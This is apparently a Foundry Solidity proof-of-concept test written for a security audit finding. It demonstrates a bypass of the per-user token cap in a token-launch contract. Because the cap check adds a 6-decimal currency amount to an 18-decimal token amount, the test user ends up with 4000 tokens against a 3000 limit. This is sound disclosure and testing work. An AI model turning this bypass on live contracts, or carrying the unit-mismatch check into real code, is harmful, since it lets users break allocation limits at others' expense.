// SPDX-License-Identifier: GPL-3.0-only
pragma solidity ^0.8.22;

import {Test} from "forge-std/Test.sol";
import {LaunchTestBase} from "./LaunchTestBase.t.sol";
import {MockUSDC} from "./mocks/MockUSDC.sol";
import {
    LaunchGroupSettings,
    LaunchGroupStatus,
    ParticipationRequest,
    UpdateParticipationRequest,
    CurrencyConfig
} from "../src/Types.sol";

/**
 * @title PoC for M-1: maxTokenAmountPerUser bypass when currency decimals < token decimals
 *
 * Root cause: In updateParticipation(), `additionalCurrencyAmount` (currency units) is added
 * to `userTokenAmount` (token units) and compared against `maxTokenAmountPerUser` (token units).
 * When the payment currency has fewer decimals than the launch token, the currency amount is
 * numerically tiny compared to token amounts, so the max check passes even when the user
 * exceeds maxTokenAmountPerUser.
 *
 * Scenario:
 *   - Launch token: 18 decimals
 *   - Currency (USDC-like): 6 decimals
 *   - maxTokenAmountPerUser: 3000 tokens (3000 * 10^18)
 *   - User starts with 1000 tokens (1000 * 10^18), costs 1000 USDC (1000 * 10^6)
 *   - User updates to 4000 tokens (exceeds max of 3000), additional cost = 3000 USDC (3000 * 10^6)
 *   - Check: userTokenAmount(1000*10^18) + additionalCurrencyAmount(3000*10^6) > maxTokenAmountPerUser(3000*10^18)
 *   - 1000*10^18 + 3,000,000 > 3000*10^18  → FALSE (passes, bug!)
 *   - User ends up with 4000 tokens > 3000 max
 */
contract LaunchPoC_M1_MaxTokenBypass is Test, LaunchTestBase {
    MockUSDC public usdc;
    bytes32 public usdcLaunchGroupId = bytes32(uint256(2));

    function setUp() public {
        _setUpLaunch();
        vm.startPrank(admin.addr);
        usdc = new MockUSDC();

        // Setup launch group with USDC (6 decimals) as currency, launch token has 18 decimals
        // tokenPriceBps = 1 * 10^6 means 1 token = 1 USDC numerically
        CurrencyConfig memory usdcConfig =
            CurrencyConfig({tokenPriceBps: 1 * 10 ** usdc.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(), // 3000 tokens max per user
            status: LaunchGroupStatus.ACTIVE
        });
        launch.createLaunchGroup(usdcLaunchGroupId, address(usdc), usdcConfig, settings);

        // Fund user1 with USDC (admin owns the freshly minted USDC)
        usdc.transfer(user1, 10_000 * 10 ** 6);
        vm.stopPrank();
    }

    function test_M1_MaxTokenAmountPerUserBypass() public {
        // User1 participates with 1000 tokens (costs 1000 USDC)
        uint256 initialTokenAmount = 1000 * 10 ** launch.tokenDecimals();
        bytes32 participationId = bytes32(uint256(100));

        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: usdcLaunchGroupId,
            launchParticipationId: participationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: initialTokenAmount,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.startPrank(user1);
        usdc.approve(
            address(launch),
            _getCurrencyAmount(usdcLaunchGroupId, address(usdc), initialTokenAmount)
        );
        launch.participate(request, signature);
        vm.stopPrank();

        // Verify user1 has 1000 tokens recorded
        uint256 userTokens = launch.getUserTokensByLaunchGroup(usdcLaunchGroupId, testUserId);
        assertEq(userTokens, initialTokenAmount, "User should have 1000 tokens after initial participation");

        // Now user1 tries to update to 4000 tokens — exceeds maxTokenAmountPerUser of 3000
        uint256 newTokenAmount = 4000 * 10 ** launch.tokenDecimals();
        bytes32 newParticipationId = bytes32(uint256(101));

        UpdateParticipationRequest memory updateRequest = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: usdcLaunchGroupId,
            prevLaunchParticipationId: participationId,
            newLaunchParticipationId: newParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: newTokenAmount,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory updateSignature = _signRequest(abi.encode(updateRequest));

        uint256 additionalCurrencyAmount =
            _getCurrencyAmount(usdcLaunchGroupId, address(usdc), newTokenAmount - initialTokenAmount);

        vm.startPrank(user1);
        usdc.approve(address(launch), additionalCurrencyAmount);

        // This SHOULD revert with MaxUserTokenAllocationReached but does NOT due to the bug
        launch.updateParticipation(updateRequest, updateSignature);
        vm.stopPrank();

        // Verify the bug: user now has 4000 tokens despite maxTokenAmountPerUser being 3000
        uint256 updatedUserTokens = launch.getUserTokensByLaunchGroup(usdcLaunchGroupId, testUserId);
        assertEq(updatedUserTokens, newTokenAmount, "BUG: user exceeded maxTokenAmountPerUser (3000) and got 4000 tokens");
    }
}
